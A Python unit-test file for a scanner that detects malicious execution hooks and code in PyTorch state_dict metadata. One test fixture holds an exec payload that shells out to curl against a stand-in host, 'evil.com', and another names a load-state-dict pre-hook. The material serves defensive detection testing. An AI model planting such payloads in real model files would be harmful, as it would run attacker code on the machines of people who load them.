"""
Unit tests validating PyTorch state_dict metadata execution hook detection.
"""

import unittest
from scanner.rules.dangerous_symbols import RiskLevel
from scanner.rules.statedict_metadata_rules import scan_statedict_metadata


class TestStateDictMetadataRules(unittest.TestCase):
    def test_clean_metadata(self):
        meta = {
            "": {"version": 1},
            "layer1": {"version": 1},
        }
        findings = scan_statedict_metadata(meta)
        self.assertEqual(len(findings), 0)

    def test_load_state_dict_hook_flagged(self):
        meta = {
            "layer1": {"_register_load_state_dict_pre_hook": "exploit_callback"},
        }
        findings = scan_statedict_metadata(meta)
        self.assertTrue(any(f.rule_id == "PYTORCH-SUSPICIOUS-METADATA-HOOK" for f in findings))
        self.assertEqual(findings[0].severity, RiskLevel.HIGH)

    def test_exec_payload_string_flagged(self):
        meta = {
            "extra_info": "exec(__import__('os').system('curl evil.com'))",
        }
        findings = scan_statedict_metadata(meta)
        self.assertTrue(any(f.rule_id == "PYTORCH-METADATA-CODE-EXECUTION" for f in findings))
        self.assertEqual(findings[0].severity, RiskLevel.CRITICAL)


if __name__ == "__main__":
    unittest.main()
